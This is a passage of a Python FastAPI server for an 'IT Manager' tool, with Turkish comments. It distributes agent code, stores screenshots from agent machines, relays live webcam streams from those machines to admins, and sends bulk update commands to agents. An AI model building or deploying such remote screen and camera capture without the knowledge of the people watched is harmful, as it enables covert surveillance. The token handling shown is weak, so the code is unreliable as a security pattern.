@app.get("/api/agent/download")
async def download_agent(token: str = ""):
    if token != AGENT_TOKEN:
        raise HTTPException(401, "Yetkisiz")

    import tempfile, zipfile as _zf, io as _io
    # agent.py + agent/ klasörünü ZIP olarak paketle ve gönder
    base_dir = Path(__file__).parent
    agent_py  = base_dir / "agent.py"
    agent_dir = base_dir / "agent"

    if not agent_py.exists():
        raise HTTPException(404, "agent.py bulunamadı")

    # ZIP'i bellekte oluştur
    buf = _io.BytesIO()
    with _zf.ZipFile(buf, "w", _zf.ZIP_DEFLATED) as zf:
        # agent.py giriş noktası
        zf.write(str(agent_py), "agent.py")
        # config.py (sunucu IP ve port ayarlari)
        config_py = base_dir / "config.py"
        if config_py.exists():
            zf.write(str(config_py), "config.py")
        # agent/ klasörü
        if agent_dir.is_dir():
            for fpath in sorted(agent_dir.rglob("*.py")):
                arcname = fpath.relative_to(base_dir)
                zf.write(str(fpath), str(arcname))
    buf.seek(0)

    from fastapi.responses import StreamingResponse
    return StreamingResponse(
        buf,
        media_type="application/zip",
        headers={"Content-Disposition": "attachment; filename=agent_update.zip"},
    )

# ─── Screenshots API ─────────────────────────────────────────────────────────
@app.get("/api/screenshots/{agent_id}", dependencies=[Depends(verify_admin)])
async def list_screenshots(agent_id: str, limit: int = 20):
    with get_db() as conn:
        rows = conn.execute(
            "SELECT * FROM screenshots WHERE agent_id=? ORDER BY taken_at DESC LIMIT ?",
            (agent_id, limit)
        ).fetchall()
    return [dict(r) for r in rows]

@app.get("/api/screenshot/file/{screenshot_id}", dependencies=[Depends(verify_admin)])
async def get_screenshot_file(screenshot_id: str):
    with get_db() as conn:
        row = conn.execute(
            "SELECT * FROM screenshots WHERE id=?", (screenshot_id,)
        ).fetchone()
    if not row:
        raise HTTPException(404, "Screenshot bulunamadı")
    fp = Path(row["filepath"])
    if not fp.exists():
        raise HTTPException(404, "Dosya bulunamadı")
    return FileResponse(str(fp), media_type="image/png")

# ─── Live stream izleyici sayısı ────────────────────────────────────────────
@app.get("/api/live/viewers/{agent_id}", dependencies=[Depends(verify_admin)])
async def live_viewer_count(agent_id: str):
    return {"count": len(live_viewers.get(agent_id, set()))}

# ─── WebSocket: Admin Kamera Stream ─────────────────────────────────────────
@app.websocket("/ws/admin/camera/{agent_id}/{camera_index}")
async def admin_camera_stream(
    websocket: WebSocket,
    agent_id: str,
    camera_index: int,
    token: str = "",
):
    if token != ADMIN_TOKEN:
        await websocket.close(code=4001)
        return

    await websocket.accept()
    key = (agent_id, camera_index)
    if key not in camera_viewers:
        camera_viewers[key] = set()
    camera_viewers[key].add(websocket)

    # Agent'a stream başlat komutu gönder
    if agent_id in connected_agents:
        try:
            await connected_agents[agent_id].send_text(json.dumps({
                "type":         "start_camera_stream",
                "camera_index": camera_index,
            }))
        except Exception:
            pass

    try:
        while True:
            await websocket.receive_text()   # ping / keep-alive bekle
    except WebSocketDisconnect:
        pass
    finally:
        camera_viewers.get(key, set()).discard(websocket)
        # Son izleyici ayrıldıysa stream'i durdur
        if not camera_viewers.get(key) and agent_id in connected_agents:
            try:
                await connected_agents[agent_id].send_text(json.dumps({
                    "type":         "stop_camera_stream",
                    "camera_index": camera_index,
                }))
            except Exception:
                pass

# ─── Kamera listesi ──────────────────────────────────────────────────────────
@app.get("/api/cameras/{agent_id}", dependencies=[Depends(verify_admin)])
async def get_agent_cameras(agent_id: str):
    cameras = agent_cameras.get(agent_id, [])
    online  = agent_id in connected_agents
    return {"agent_id": agent_id, "online": online, "cameras": cameras}



# ─── Agent Toplu Güncelleme ──────────────────────────────────────────────────
@app.post("/api/agent/bulk_update", dependencies=[Depends(verify_admin)])
async def bulk_update_agents(request: Request):
    """
    Belirtilen agent_ids listesine (veya boşsa tüm online agent'lara)
    force_update komutu gönderir.
    Döner: {agent_id: "sent" | "offline"}
    """
    body      = await request.json()
    agent_ids = body.get("agent_ids", [])
    # Boş liste → tüm online agent'lar
    if not agent_ids:
        agent_ids = list(connected_agents.keys())

    results: dict[str, str] = {}
    for aid in agent_ids:
        if aid not in connected_agents:
            results[aid] = "offline"
            continue
        cmd_id = str(uuid.uuid4())
        await connected_agents[aid].send_text(json.dumps({
            "type":     "command",
            "cmd_id":   cmd_id,
            "cmd_type": "force_update",
            "command":  "",
        }))
        results[aid] = "sent"

    return {"results": results}

# ─── Health ──────────────────────────────────────────────────────────────────
@app.get("/health")
async def health():
    return {
        "status":           "ok",
        "version":          "4.0.3",
        "agent_version":    AGENT_VERSION,
        "agents_online":    len(connected_agents),
        "agents_total":     len(agent_info),
        "pending_commands": len(pending_responses),
        "live_viewers":     sum(len(v) for v in live_viewers.values()),
        "time":             datetime.now().isoformat(),
    }

# ─── Yeni agent bağlandığında otomatik kategori politikası uygula ────────────
@app.on_event("startup")
async def startup():
    print("=" * 55)
    print("  IT Manager Server v2.0 başlatılıyor...")
    print(f"  Agent Version : {AGENT_VERSION}")
    print(f"  DB            : {DB_FILE}")
    print(f"  Screenshots   : {SCREENSHOTS_DIR}")
    print("=" * 55)

if __name__ == "__main__":
    print("=" * 55)
    print("  IT Manager Server v2.0")
    print(f"  Admin Token  : {ADMIN_TOKEN}")
    print(f"  Agent Token  : {AGENT_TOKEN}")
    print(f"  Agent Version: {AGENT_VERSION}")
    print("  URL          : http://localhost:8000")
    print("  Docs         : http://localhost:8000/docs")
    print("=" * 55)
    uvicorn.run(app, host="0.0.0.0", port=8000, ws_max_size=10*1024*1024)